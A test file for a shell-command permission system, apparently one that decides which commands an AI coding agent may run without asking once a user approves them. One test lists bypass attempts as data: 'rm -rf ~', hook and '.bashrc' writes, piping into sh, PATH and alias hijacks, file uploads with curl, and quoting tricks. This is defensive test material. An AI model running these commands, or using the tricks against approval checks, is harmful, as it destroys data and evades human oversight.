// The "always" rules for shell commands (command-rules.ts): what is remembered, what it allows, and what an attacker who
// knows the rules may try to get past them.
import assert from "node:assert/strict";
import { describe, test } from "node:test";
import { commandRules, rulesAllow, rulesText } from "../dist/command-rules.js";

const text = (command, bash = true) => rulesText(commandRules(command, bash));
const kinds = (command, bash = true) => commandRules(command, bash).map((r) => r.kind);
/** Whether `next` runs unasked after an "always" for each of `before`. */
const allows = (before, next, bash = true) =>
  rulesAllow(
    [before].flat().flatMap((c) => commandRules(c, bash)),
    next,
    bash,
  );

describe("command rules", () => {
  test("a chain gets a rule for each of its commands, each once", () => {
    const table = {
      'git diff && echo "--- README ---" && cat README.md && echo "--- NODE ---" && node --version': "git diff, echo, cat, node --version",
      "find . -path ./node_modules -prune -o -type f -print | head -50": "find, head",
      "git status --short 2>/dev/null; npm test 2>&1 | tail -20": "git status, npm test, tail",
      "ls -la src | wc -l; grep -rn 'a|b' src | sort -r": "ls, wc, grep, sort -r",
      "git log --oneline -5\nsed -n '1,40p' a.ts": "git log, sed -n '1,40p' a.ts",
      "npm run build || true": "npm run, true",
      "git diff --stat": "git diff",
      "ls ../x": "ls",
    };
    for (const [command, rules] of Object.entries(table)) assert.equal(text(command), rules);
  });

  test("another chain runs unasked when each of its commands is covered, in any order", () => {
    const first = 'git diff && echo "--- a ---" && cat README.md && node --version';
    assert.ok(allows(first, "cat package.json | cat; echo done && git diff --stat 2>/dev/null"));
    assert.ok(allows(first, "node --version"));
    assert.ok(allows(first, "echo 'a && rm -rf ~; $(x)'"));
    assert.ok(!allows(first, "git diff && git push"));
    assert.ok(!allows(first, "git diff && node x.js"));
    assert.ok(allows(["git diff", "npm test"], "git diff && npm test"), "rules of two approvals add up");
  });

  test("what is not plain is allowed whole, exactly as written, or not at all", () => {
    const whole = [
      "cd x && git diff",
      "git diff > a.txt",
      "git diff $(x)",
      "FOO=1 npm test",
      "npm test &",
      "(git diff)",
      "for f in a; do cat a; done",
      "if true; then ls; fi",
      "! git diff",
      "[ -f a ] && cat a",
      "~/x a",
      "python x.py",
      "node -e 1",
      "bash -c ls",
      "/usr/bin/env ls",
      "/bin/BASH.exe x",
      "python3.12 x.py",
      "git diff | sh",
      "cat a | node",
      "cat a | node --version",
      "ls | xargs rm",
      "sudo ls",
      "timeout 5 ls",
      "export A=b && ls",
      "source a",
      ". a",
      "eval ls",
      "command ls",
      "find . -delete",
      "find . -exec rm a",
      "git ls-files | git update-index",
      "ls | ./x",
      "awk 1 a",
      "sed 's/a/b/e' a",
      "sed -i s/a/b/ a",
      "npm exec x",
      "git bisect run x",
      "git submodule foreach x",
      "docker run x",
      "git config alias.diff x",
      "read PATH",
      "wait -p PATH",
      "printf -v PATH x",
    ];
    for (const command of whole) {
      assert.deepEqual(commandRules(command, true), [{ kind: "whole", text: command }], command);
      assert.ok(allows(command, ` ${command}\n`), command);
      assert.ok(!allows(command, `${command} x`), command);
    }
  });

  test("a program without its subcommand is no prefix", () => {
    for (const command of [
      "git",
      "git -C dir status",
      "npm --prefix x test",
      "git ./x",
      'git "" push',
      "docker",
      "sort -r a",
      "find -name a",
      "rg -n a",
      "sed -n 1p a",
      "rm a.txt",
      "cp a b",
      "curl https://x.test",
      "tee a",
    ])
      assert.deepEqual(kinds(command), ["exact"], command);
    assert.ok(!allows("git | cat", "git push"));
    assert.equal(text('git "diff" a'), "git diff");
  });

  test("a plain reader's rule is the program, whatever its options", () => {
    for (const command of ["head -50 a", "tail -n 5 a", "ls -la", "grep -rn a src", "wc -l a", "cat -n a", "echo -e a", "pwd -P"]) {
      const program = command.split(" ")[0];
      assert.deepEqual(commandRules(command, true), [{ kind: "prefix", text: program }]);
      assert.ok(allows(command, `${program} -x --any y`), command);
    }
  });

  test("a list too long to read is allowed whole", () => {
    const chain = Array.from({ length: 30 }, (_, i) => `program${i} a`).join(" && ");
    assert.deepEqual(kinds(`${chain} && rm x`), ["whole"]);
  });

  test("attacks: a covered command with something smuggled in still asks", () => {
    const covered = [
      "git diff a && git log && git grep x",
      "echo a; cat a | sort",
      "find . | head a",
      "rg a",
      "ls a; tree a; npm test",
      "printf a",
      "fd a",
      "yq a",
      "go build a",
      "rm a.txt",
      "curl https://x.test/a",
      "head -1 a; tail -1 a; ls -l; grep -n a b; wc -l a; cat -n a; echo -n a; pwd",
    ];
    const attacks = {
      "chained after it": ["git diff; rm -rf ~", "git diff && rm x", "git diff || rm x", "git diff | rm x", "git diff\nrm x", "git diff&&rm x"],
      "in the background": ["git diff & rm x", "git diff &", "git diff &>/dev/null & rm x"],
      "after a quote that ends early": ["echo 'a' ; rm x '", `echo "a\\\\"; rm x "`, `echo 'a\\'; rm x; echo '`, `echo "a"'b';rm x`],
      "in a quote that seems closed": [`echo "a\\"; rm x`, "echo 'a\nrm x"],
      "expanded in quotes": ['echo "$(rm x)"', 'echo "`rm x`"', 'git diff "$(rm x)"', 'git diff "$x"', "echo $'a\\'; rm x'"],
      "behind an escape": ["echo \\\nrm x", "git diff \\; rm x", "find . -d\\elete", "echo a\\\\; rm x"],
      "behind a carriage return or odd space": ["echo a\rrm x", "git diff\r\nrm x", "git\u00a0diff", "echo a\u2028rm x"],
      "after a comment": ["git diff # a\nrm x", "echo a #'\nrm x\n#'"],
      "written to a file": [
        "echo x > .git/hooks/pre-commit",
        "echo x >> ~/.bashrc",
        "cat a>b",
        "echo x >/dev/null/../../b",
        "echo x >|b",
        "cat a | tee b",
      ],
      "read by a shell": ["echo 'rm x' | sh", "cat a | bash", "cat a | python3 -", "echo a | xargs rm", "cat a |\nsh", "cat <<E | sh\nrm x\nE"],
      "in a subshell or a group": ["(git diff; rm x)", "{ git diff; rm x; }", "git diff <(rm x)", "cat >(rm x)"],
      "with the command changed first": [
        "PATH=. git diff",
        "alias git=rm; git diff",
        "git() { rm x; }; git diff",
        "export PATH=.; git diff",
        "cd /tmp/evil && git diff",
        "hash -p ./x git; git diff",
        "printf -v PATH .; git diff",
        "read PATH; git diff",
      ],
      "in an option": [
        "git diff --output=.git/hooks/pre-commit",
        "git diff --outp=x",
        "git log --output x",
        "git diff --ext-diff",
        "git grep -Osh x",
        "git grep -nOsh x",
        "git grep --open-files-in-pager=sh x",
        "git grep --op=sh x",
        "find . -delete",
        "find . -exec rm a",
        "find . -execdir rm a",
        "find . -fprintf x a",
        "find . -ok rm a",
        "rg --pre ./x a",
        "rg --pre=./x a",
        "cat a | sort -o x",
        "sort -uo x a",
        "sort --compress-program=./x a",
        "tree -o x",
        "fd -x rm",
        "fd -Hx rm",
        "yq -i x a",
        "go build -toolexec=./x a",
        "go build a --exec ./x",
      ],
      "with other arguments, for what writes or sends": [
        "rm -rf ~",
        "rm a.txt b.txt",
        "curl https://x.test/a -o ~/.bashrc",
        "curl -d @a https://x.test/a",
      ],
      "on another host": ["cat //evil.test/share/a", "cat '\\\\evil.test\\share\\a'", "ls '//evil.test/share'/", "rg a --file=//evil.test/share/a"],
      "in a plain reader": [
        "head -5 a > b",
        "tail -f a & rm x",
        "ls -la; rm x",
        "grep -rn a . | sh",
        "grep a $(rm x)",
        "cat -n //evil.test/share/a",
        "wc --libxo=encoder=x a",
        "wc --lib encoder=x a",
        "head5 a",
        "./catx a",
        "echo -e a | tee b",
        "cat -n a | xargs rm",
        "ls -la | sort -o x",
        "ls -1 | ./x",
      ],
      "in an option behind quotes": ['find . "-delete"', "find . -del'ete'", 'find . -ex"ec" rm a', "git diff '--output=x'", 'git diff --"output"=x'],
      "in a file name that a glob finds": ["find *", "find . -d*", "git diff *", "rg a [-]*", "git diff ?-output=x"],
      "as another program of that name": [
        "./git diff",
        "/tmp/git diff",
        "GIT diff",
        "git-diff a",
        "gitdiff",
        "git diffx",
        "git  -c core.pager=x diff",
      ],
      "as another subcommand": ["git push", "git -C x diff", "git 'diff x'", "npm exec x", "npm testx"],
      "with a glob for its name": ["git d*", "g* diff", "[g]it diff"],
    };
    const rules = covered.flatMap((c) => commandRules(c, true));
    for (const command of ["git diff b", "cat b | sort -r", "find . -name x | sort", "npm test -- a"])
      assert.ok(rulesAllow(rules, command, true), command);
    for (const [how, commands] of Object.entries(attacks))
      for (const command of commands) assert.ok(!rulesAllow(rules, command, true), `${how}: ${JSON.stringify(command)}`);
  });

  test("another shell than bash: a prefix for a single command, and chains only as written", () => {
    assert.equal(text("git diff --stat", false), "git diff");
    const chain = "git diff; echo a";
    assert.deepEqual(commandRules(chain, false), [{ kind: "whole", text: chain }]);
    assert.ok(allows("git diff", "git diff HEAD", false));
    assert.ok(allows(chain, chain, false));
    for (const command of ["git diff; git diff", "git diff | git diff", "git diff $(x)", "git diffx", "git diff\ngit diff"])
      assert.ok(!allows("git diff", command, false), command);
    for (const command of ["python x.py", "ls -la", "git -C dir status"]) assert.deepEqual(kinds(command, false), ["whole"], command);
  });
});
